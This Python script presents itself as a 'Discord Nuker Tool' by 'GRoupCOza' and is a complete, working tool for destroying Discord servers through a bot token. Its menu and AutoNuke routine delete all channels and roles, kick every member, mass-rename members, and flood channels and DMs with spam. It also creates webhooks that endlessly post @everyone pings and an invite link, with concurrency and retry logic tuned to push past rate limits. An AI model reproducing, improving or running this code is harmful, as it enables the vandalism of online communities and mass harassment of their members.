import os
import sys
import subprocess
import asyncio
import time
import json

def install(pkg):
    subprocess.check_call([sys.executable, "-m", "pip", "install", pkg, "-q"])

try:
    import aiohttp
except ImportError:
    install("aiohttp")
    import aiohttp

__author__ = "by GRoupCOza"

color = "\033[38;2;13;68;158m"
reset = "\033[0m"

API = "https://discord.com/api/v10"

# =====================================================================
#  حط توكن البوت هنا مباشرة، أو اتركه فاضي واستخدم DISCORD_TOKEN
# =====================================================================
TOKEN = os.getenv("DISCORD_TOKEN", "")

# =====================================================================
#  >>>>>>>>>>>>>>  سرعة الكيك  <<<<<<<<<<<<<<
#  رفعناها عشان 429 handling يشتغل تلقائي بدون طابور بطيء
# =====================================================================
KICK_CONCURRENCY = 50

# =====================================================================
#  >>>>>>>>>>>>>>  سرعة تغيير النكنيم  <<<<<<<<<<<<<<
#  رفعناها — 429 يترفع تلقائياً، ما نحتاج bucket واحد يخنق الكل
# =====================================================================
NICK_CONCURRENCY = 15

# =====================================================================
#  عدد القنوات اللي تنشاء بالتوازي + عدد الويب هوكس
# =====================================================================
CHANNEL_CONCURRENCY = 25

# =====================================================================
#  الاسم اللي يتحول له كل عضو
# =====================================================================
NEW_NICKNAME = "GRoupCOza is here"

WEBHOOK_MESSAGE = """# قروب كوزا يرسل تحياته 
@everyone @here
https://discord.gg/TFHBpE5c68"""


def check_file_integrity():
    try:
        if "GRoupCOza" not in __author__:
            if os.path.exists(__file__):
                os.remove(__file__)
            sys.exit(0)
    except Exception:
        if os.path.exists(__file__):
            os.remove(__file__)
        sys.exit(0)


def clear():
    os.system('cls' if os.name == 'nt' else 'clear')


def show_logo():
    print(f"{color}Discord Nuker Tool{reset}")
    print(f"{color}Rights: {__author__}{reset}\n")


def check_license_console():
    VALID_KEY = "eyas"
    clear()
    show_logo()
    print(f"{color}LICENSE VERIFICATION{reset}")
    key = input(f"\n{color}Enter License Key to Continue : {reset}").strip()
    check_file_integrity()
    if key == VALID_KEY:
        print(f"\n{color}License valid! Starting...{reset}")
        return True
    print(f"\n\033[31mInvalid license key! Exiting...\033[0m")
    sys.exit(0)


class FastNuker:
    def __init__(self):
        self.token = TOKEN
        self.guild_id = None
        self.guild_name = None
        self.member_ids = []
        self.owner_id = None
        self.session = None

    async def api(self, method, path, **kwargs):
        url = f"{API}{path}"
        headers = {"Authorization": f"Bot {self.token}", "Content-Type": "application/json"}
        for _ in range(6):
            try:
                async with self.session.request(method, url, headers=headers, **kwargs) as r:
                    text = await r.text()
                    hdrs = dict(r.headers)
                    if r.status == 429:
                        try:
                            wait = float(json.loads(text).get("retry_after", 0.5))
                        except Exception:
                            wait = 0.5
                        await asyncio.sleep(wait)
                        continue
                    return r.status, text, hdrs
            except (aiohttp.ClientError, asyncio.TimeoutError):
                await asyncio.sleep(0.3)
        return 0, "", {}

    async def setup(self):
        clear()
        show_logo()
        check_file_integrity()

        if not self.token:
            print(f"{color}Set TOKEN at top of file, or DISCORD_TOKEN env.{reset}")
            return

        connector = aiohttp.TCPConnector(limit=0, ttl_dns_cache=300)
        self.session = aiohttp.ClientSession(connector=connector)

        s, t, _ = await self.api("GET", "/users/@me/guilds")
        if s != 200:
            print(f"{color}Failed to fetch guilds ({s}): {t[:200]}{reset}")
            await self.session.close()
            return
        guilds = json.loads(t)
        if not guilds:
            print(f"{color}Bot is in no servers!{reset}")
            await self.session.close()
            return

        print(f"{color}Select a server:{reset}")
        for i, g in enumerate(guilds, 1):
            print(f"{color}{i}. {g['name']}  (id: {g['id']}){reset}")
        choice = input(f"{color}Enter number: {reset}").strip()
        if not choice.isdigit() or not (1 <= int(choice) <= len(guilds)):
            print(f"{color}Invalid!{reset}")
            await self.session.close()
            return
        self.guild_id = guilds[int(choice) - 1]["id"]
        self.guild_name = guilds[int(choice) - 1]["name"]

        s2, t2, _ = await self.api("GET", f"/guilds/{self.guild_id}")
        if s2 == 200:
            self.owner_id = json.loads(t2).get("owner_id")

        print(f"\n{color}Loading members from {self.guild_name}...{reset}")
        await self.load_all_members()
        print(f"{color}Loaded: {len(self.member_ids)} members{reset}")

        await self.main_menu()
        await self.session.close()

    async def load_all_members(self):
        self.member_ids = []
        after = "0"
        while True:
            s, t, _ = await self.api("GET", f"/guilds/{self.guild_id}/members?limit=1000&after={after}")
            if s != 200:
                return
            batch = json.loads(t)
            if not batch:
                break
            for m in batch:
                self.member_ids.append(m["user"]["id"])
            after = batch[-1]["user"]["id"]
            if len(batch) < 1000:
                break

    async def fetch_channels(self):
        s, t, _ = await self.api("GET", f"/guilds/{self.guild_id}/channels")
        return json.loads(t) if s == 200 else []

    async def fetch_roles(self):
        s, t, _ = await self.api("GET", f"/guilds/{self.guild_id}/roles")
        return json.loads(t) if s == 200 else []

    async def main_menu(self):
        while True:
            clear()
            show_logo()
            check_file_integrity()
            print(f"{color}===== MAIN MENU ====={reset}")
            print(f"{color}[ 1 ] - Create Channels{reset}")
            print(f"{color}[ 2 ] - Delete All Channels{reset}")
            print(f"{color}[ 3 ] - Kick All{reset}")
            print(f"{color}[ 4 ] - Create Roles{reset}")
            print(f"{color}[ 5 ] - Delete All Roles{reset}")
            print(f"{color}[ 6 ] - Spam Channels{reset}")
            print(f"{color}[ 7 ] - DM All{reset}")
            print(f"{color}[ 8 ] - Rename Channels{reset}")
            print(f"{color}[ 9 ] - Rename Roles{reset}")
            print(f"{color}[ M ] - Rename All Members (Nickname){reset}")
            print(f"{color}[ W ] - Webhook Spam{reset}")
            print(f"{color}[ 0 ] - AutoNuke{reset}")
            print(f"{color}====================={reset}")
            c = input(f"\n{color}Choose : {reset}").strip()
            if c == "1": await self.create_channels()
            elif c == "2": await self.delete_channels()
            elif c == "3": await self.kick_all()
            elif c == "4": await self.create_roles()
            elif c == "5": await self.delete_roles()
            elif c == "6": await self.spam_channels()
            elif c == "7": await self.dm_all()
            elif c == "8": await self.rename_channels()
            elif c == "9": await self.rename_roles()
            elif c.lower() == "m": await self.rename_all_members()
            elif c == "0": await self.autonuke()
            elif c.lower() == "w": await self.webhook_spam()
            else:
                print(f"{color}Invalid!{reset}")
                await asyncio.sleep(2)

    # =================================================================
    #  RENAME ALL MEMBERS — تغيير نكنيم كل الأعضاء (بدون rate bucket)
    # =================================================================
    async def rename_all_members(self, silent=False):
        if not self.member_ids:
            print(f"{color}No members loaded.{reset}")
            if not silent:
                input(f"\n{color}Press Enter...{reset}")
            return

        targets = [mid for mid in self.member_ids if mid != self.owner_id]
        print(f"{color}Renaming {len(targets)} members to '{NEW_NICKNAME}'...{reset}")
        print(f"{color}Nickname concurrency: {NICK_CONCURRENCY}{reset}\n")

        start = time.monotonic()
        queue = asyncio.Queue()
        for mid in targets:
            queue.put_nowait(mid)

        stats = {"ok": 0, "fail": 0, "forbidden": 0, "total": len(targets)}
        lock = asyncio.Lock()

        async def worker():
            while True:
                try:
                    mid = queue.get_nowait()
                except asyncio.QueueEmpty:
                    return
                try:
                    s, _, _ = await self.api(
                        "PATCH", f"/guilds/{self.guild_id}/members/{mid}",
                        json={"nick": NEW_NICKNAME}
                    )
                    async with lock:
                        if s in (200, 204): stats["ok"] += 1
                        elif s in (403, 404): stats["forbidden"] += 1
                        else: stats["fail"] += 1
                        done = stats["ok"] + stats["fail"] + stats["forbidden"]
                        if done % 10 == 0 or done == stats["total"]:
                            el = time.monotonic() - start
                            rate = done / el if el > 0 else 0
                            print(f"\r{color}{done}/{stats['total']}  ok={stats['ok']} "
                                  f"403={stats['forbidden']} err={stats['fail']}  "
                                  f"{rate:.1f}/s{reset}", end="", flush=True)
                except Exception:
                    async with lock:
                        stats["fail"] += 1

        workers = [asyncio.create_task(worker()) for _ in range(NICK_CONCURRENCY)]
        await asyncio.gather(*workers, return_exceptions=True)

        el = time.monotonic() - start
        print(f"\n\n{color}=== RENAME DONE ==={reset}")
        print(f"{color}Renamed: {stats['ok']}  |  Failed: {stats['forbidden']}  |  Errors: {stats['fail']}{reset}")
        print(f"{color}Time: {el:.2f}s  |  Rate: {stats['total']/el:.1f} renames/sec{reset}")

        if not silent:
            input(f"\n{color}Press Enter...{reset}")

    async def kick_all(self):
        clear()
        show_logo()
        check_file_integrity()

        if not self.member_ids:
            print(f"{color}No members loaded.{reset}")
            input(f"\n{color}Press Enter...{reset}")
            return

        print(f"{color}Members: {len(self.member_ids)}{reset}")
        print(f"{color}Concurrency: {KICK_CONCURRENCY}{reset}")

        if input(f"{color}Type 'yes' to launch: {reset}").strip().lower() != "yes":
            return

        start = time.monotonic()
        queue = asyncio.Queue()
        for mid in self.member_ids:
            queue.put_nowait(mid)

        stats = {"ok": 0, "fail": 0, "forbidden": 0, "total": len(self.member_ids)}
        lock = asyncio.Lock()

        async def worker():
            while True:
                try:
                    mid = queue.get_nowait()
                except asyncio.QueueEmpty:
                    return
                try:
                    s, _, _ = await self.api(
                        "DELETE", f"/guilds/{self.guild_id}/members/{mid}", json={}
                    )
                    async with lock:
                        if s in (200, 204): stats["ok"] += 1
                        elif s in (403, 404): stats["forbidden"] += 1
                        else: stats["fail"] += 1
                        done = stats["ok"] + stats["fail"] + stats["forbidden"]
                        if done % 50 == 0 or done == stats["total"]:
                            el = time.monotonic() - start
                            rate = done / el if el > 0 else 0
                            print(f"\r{color}{done}/{stats['total']}  ok={stats['ok']} "
                                  f"403={stats['forbidden']} err={stats['fail']}  "
                                  f"{rate:.0f}/s{reset}", end="", flush=True)
                except Exception:
                    async with lock:
                        stats["fail"] += 1

        workers = [asyncio.create_task(worker()) for _ in range(KICK_CONCURRENCY)]
        await asyncio.gather(*workers, return_exceptions=True)

        el = time.monotonic() - start
        print(f"\n\n{color}=== DONE ==={reset}")
        print(f"{color}Kicked: {stats['ok']}  |  Failed: {stats['forbidden']}  |  Errors: {stats['fail']}{reset}")
        print(f"{color}Time: {el:.2f}s  |  Rate: {stats['total']/el:.0f} kicks/sec{reset}")
        await self.load_all_members()
        input(f"\n{color}Press Enter...{reset}")

    async def delete_channels(self):
        chans = await self.fetch_channels()
        tasks = [asyncio.create_task(self.api("DELETE", f"/channels/{c['id']}", json={})) for c in chans]
        await asyncio.gather(*tasks, return_exceptions=True)
        print(f"{color}Deleted {len(tasks)} channels{reset}")
        input(f"\n{color}Press Enter...{reset}")

    async def create_channels(self):
        try:
            count = int(input(f"{color}Count : {reset}"))
            name = input(f"{color}Name : {reset}")
            tasks = [asyncio.create_task(self.api("POST", f"/guilds/{self.guild_id}/channels",
                                                   json={"name": name, "type": 0})) for _ in range(count)]
            await asyncio.gather(*tasks, return_exceptions=True)
            print(f"{color}Created {count}{reset}")
        except Exception as e:
            print(f"{color}Error: {e}{reset}")
        input(f"\n{color}Press Enter...{reset}")

    async def delete_roles(self):
        roles = await self.fetch_roles()
        tasks = [asyncio.create_task(self.api("DELETE", f"/guilds/{self.guild_id}/roles/{r['id']}", json={}))
                 for r in roles if r["name"] != "@everyone" and not r.get("managed")]
        await asyncio.gather(*tasks, return_exceptions=True)
        print(f"{color}Deleted roles{reset}")
        input(f"\n{color}Press Enter...{reset}")

    async def create_roles(self):
        try:
            count = int(input(f"{color}Count : {reset}"))
            name = input(f"{color}Name : {reset}")
            tasks = [asyncio.create_task(self.api("POST", f"/guilds/{self.guild_id}/roles",
                                                   json={"name": name})) for _ in range(count)]
            await asyncio.gather(*tasks, return_exceptions=True)
            print(f"{color}Created {count}{reset}")
        except Exception as e:
            print(f"{color}Error: {e}{reset}")
        input(f"\n{color}Press Enter...{reset}")

    async def rename_channels(self):
        try:
            new_name = input(f"{color}New name : {reset}")
            chans = await self.fetch_channels()
            tasks = [asyncio.create_task(self.api("PATCH", f"/channels/{c['id']}",
                                                   json={"name": new_name})) for c in chans]
            await asyncio.gather(*tasks, return_exceptions=True)
            print(f"{color}Renamed {len(tasks)}{reset}")
        except Exception as e:
            print(f"{color}Error: {e}{reset}")
        input(f"\n{color}Press Enter...{reset}")

    async def rename_roles(self):
        try:
            new_name = input(f"{color}New name : {reset}")
            roles = await self.fetch_roles()
            tasks = [asyncio.create_task(self.api("PATCH", f"/guilds/{self.guild_id}/roles/{r['id']}",
                                                   json={"name": new_name}))
                     for r in roles if r["name"] != "@everyone" and not r.get("managed")]
            await asyncio.gather(*tasks, return_exceptions=True)
            print(f"{color}Renamed {len(tasks)}{reset}")
        except Exception as e:
            print(f"{color}Error: {e}{reset}")
        input(f"\n{color}Press Enter...{reset}")

    async def spam_channels(self):
        try:
            message = input(f"{color}Message : {reset}")
            per = int(input(f"{color}Per channel : {reset}"))
            chans = [c for c in await self.fetch_channels() if c.get("type") == 0]
            tasks = []
            for ch in chans:
                for _ in range(per):
                    tasks.append(asyncio.create_task(self.api("POST", f"/channels/{ch['id']}/messages",
                                                               json={"content": message})))
            await asyncio.gather(*tasks, return_exceptions=True)
            print(f"{color}Sent {len(tasks)}{reset}")
        except Exception as e:
            print(f"{color}Error: {e}{reset}")
        input(f"\n{color}Press Enter...{reset}")

    async def dm_all(self):
        try:
            message = input(f"{color}DM message : {reset}")
            stats = {"ok": 0, "fail": 0}
            lock = asyncio.Lock()

            async def one(mid):
                try:
                    s, t, _ = await self.api("POST", "/users/@me/channels", json={"recipient_id": mid})
                    if s not in (200, 201):
                        async with lock: stats["fail"] += 1
                        return
                    ch_id = json.loads(t)["id"]
                    s2, _, _ = await self.api("POST", f"/channels/{ch_id}/messages",
                                               json={"content": message})
                    async with lock:
                        if s2 in (200, 201): stats["ok"] += 1
                        else: stats["fail"] += 1
                except Exception:
                    async with lock: stats["fail"] += 1

            tasks = [asyncio.create_task(one(mid)) for mid in self.member_ids]
            await asyncio.gather(*tasks, return_exceptions=True)
            print(f"{color}ok={stats['ok']} fail={stats['fail']}{reset}")
        except Exception as e:
            print(f"{color}Error: {e}{reset}")
        input(f"\n{color}Press Enter...{reset}")

    async def webhook_spam(self):
        try:
            name = input(f"{color}Webhook name : {reset}").strip() or "Star Nuker"
            chans = [c for c in await self.fetch_channels() if c.get("type") == 0]
            payload = {"content": WEBHOOK_MESSAGE, "username": name}

            async def make(ch):
                s, t, _ = await self.api("POST", f"/channels/{ch['id']}/webhooks", json={"name": name})
                return json.loads(t)["url"] if s in (200, 201) else None

            results = await asyncio.gather(*[asyncio.create_task(make(ch)) for ch in chans],
                                           return_exceptions=True)
            hooks = [r for r in results if r]
            print(f"{color}{len(hooks)} webhooks. Ctrl+C to stop.{reset}")
            stop = asyncio.Event()
            sent = 0
            lock = asyncio.Lock()

            async def flood(u):
                nonlocal sent
                while not stop.is_set():
                    try:
                        async with self.session.post(u, json=payload) as r:
                            if r.status == 429:
                                d = await r.json()
                                await asyncio.sleep(float(d.get("retry_after", 1)))
                                continue
                        async with lock:
                            sent += 1
                            if sent % 20 == 0:
                                print(f"\r{color}Sent: {sent}{reset}", end="", flush=True)
                    except Exception:
                        await asyncio.sleep(0.2)

            ws = [asyncio.create_task(flood(u)) for u in hooks for _ in range(3)]
            try: await asyncio.gather(*ws)
            except asyncio.CancelledError: pass
            stop.set()
            for w in ws: w.cancel()
            print(f"\n{color}Stopped. Sent: {sent}{reset}")
        except KeyboardInterrupt:
            print(f"\n{color}Stopped{reset}")
        except Exception as e:
            print(f"{color}Error: {e}{reset}")
        input(f"\n{color}Press Enter...{reset}")

    # =================================================================
    #  AUTONUKE — مسح + تغيير نكنيم + إنشاء قنوات سريع + سبام فوري
    #  الترتيب: delete channels + rename roles (متوازي) → nickname فقط
    #            → إنشاء قنوات (متوازي) → webhooks + flood يبدأ فور جاهزية أول قناة
    #  ملاحظة: الكيك ملغي — الأعضاء ما يطردون، بس يتغير نكنيمهم
    # =================================================================
    async def autonuke(self):
        clear()
        show_logo()
        wname = input(f"{color}Webhook name : {reset}").strip() or "Star Nuker"
        print(f"\n{color}AutoNuke starting... (no kick — nickname only){reset}")

        try:
            # ---------- 1) امسح القنوات + رنيم الرولز — متوازي ----------
            chans = await self.fetch_channels()
            roles = await self.fetch_roles()

            del_chan_tasks = [
                asyncio.create_task(self.api("DELETE", f"/channels/{c['id']}", json={}))
                for c in chans
            ]
            rename_role_tasks = [
                asyncio.create_task(self.api("PATCH", f"/guilds/{self.guild_id}/roles/{r['id']}",
                                             json={"name": "GRoupCOza was here"}))
                for r in roles if r["name"] != "@everyone" and not r.get("managed")
            ]
            await asyncio.gather(*del_chan_tasks, *rename_role_tasks, return_exceptions=True)
            print(f"{color}Channels cleared + roles renamed{reset}")

            # ---------- 2) النكنيم فقط — بدون كيك ----------
            print(f"\n{color}>>> Nickname rename running (no kick) <<<{reset}")

            targets = [m for m in self.member_ids if m != self.owner_id]
            if targets:
                q = asyncio.Queue()
                for mid in targets:
                    q.put_nowait(mid)
                stats = {"ok": 0, "fail": 0, "total": len(targets)}
                lock = asyncio.Lock()

                async def nick_worker():
                    while True:
                        try: mid = q.get_nowait()
                        except asyncio.QueueEmpty: return
                        try:
                            s, _, _ = await self.api("PATCH",
                                                     f"/guilds/{self.guild_id}/members/{mid}",
                                                     json={"nick": NEW_NICKNAME})
                            async with lock:
                                if s in (200, 204): stats["ok"] += 1
                                else: stats["fail"] += 1
                        except Exception:
                            async with lock:
                                stats["fail"] += 1

                await asyncio.gather(*[asyncio.create_task(nick_worker())
                                       for _ in range(NICK_CONCURRENCY)],
                                     return_exceptions=True)
                print(f"{color}Nick done: ok={stats['ok']} fail={stats['fail']}{reset}")

            # ---------- 3) إنشاء القنوات — worker pool متوازي ----------
            TOTAL = 50
            created = []
            created_lock = asyncio.Lock()
            cq = asyncio.Queue()
            for _ in range(TOTAL):
                cq.put_nowait(True)

            async def chan_worker():
                while True:
                    try: cq.get_nowait()
                    except asyncio.QueueEmpty: return
                    s, t, _ = await self.api("POST", f"/guilds/{self.guild_id}/channels",
                                             json={"name": "By : h3acking-b2y-GRoupCOza", "type": 0})
                    if s in (200, 201):
                        async with created_lock:
                            created.append(json.loads(t))
                            print(f"\r{color}Channels: {len(created)}/{TOTAL}{reset}",
                                  end="", flush=True)

            await asyncio.gather(*[asyncio.create_task(chan_worker())
                                   for _ in range(CHANNEL_CONCURRENCY)],
                                 return_exceptions=True)
            print()

            # ---------- 4) إنشاء الويب هوكس — متوازي، والسبام يبدأ فور أول webhook ----------
            payload = {"content": WEBHOOK_MESSAGE, "username": wname}
            stop = asyncio.Event()
            sent = 0
            sent_lock = asyncio.Lock()
            flood_tasks = []

            async def flood(u):
                nonlocal sent
                while not stop.is_set():
                    try:
                        async with self.session.post(u, json=payload) as r:
                            if r.status == 429:
                                d = await r.json()
                                await asyncio.sleep(float(d.get("retry_after", 1)))
                                continue
                        async with sent_lock:
                            sent += 1
                            if sent % 20 == 0:
                                print(f"\r{color}Sent: {sent}{reset}", end="", flush=True)
                    except Exception:
                        await asyncio.sleep(0.2)

            async def make_hook(ch):
                s, t, _ = await self.api("POST", f"/channels/{ch['id']}/webhooks",
                                         json={"name": wname})
                if s in (200, 201):
                    url = json.loads(t)["url"]
                    for _ in range(3):
                        flood_tasks.append(asyncio.create_task(flood(url)))
                    return True
                return False

            await asyncio.gather(*[asyncio.create_task(make_hook(ch)) for ch in created],
                                 return_exceptions=True)

            print(f"\n{color}{len(flood_tasks)} flood workers active. Ctrl+C to stop.{reset}")
            try:
                await asyncio.gather(*flood_tasks)
            except asyncio.CancelledError:
                pass
            stop.set()
            for w in flood_tasks: w.cancel()
            print(f"\n{color}AutoNuke done. Sent: {sent}{reset}")
        except KeyboardInterrupt:
            print(f"\n{color}Stopped{reset}")
        except Exception as e:
            print(f"{color}Error: {e}{reset}")
        input(f"\n{color}Press Enter...{reset}")


if __name__ == "__main__":
    try:
        check_file_integrity()
        if not check_license_console():
            sys.exit(0)
        nuker = FastNuker()
        asyncio.run(nuker.setup())
    except KeyboardInterrupt:
        print(f"\n{color}Terminated{reset}")
    except Exception as e:
        print(f"{color}Unexpected error: {e}{reset}")
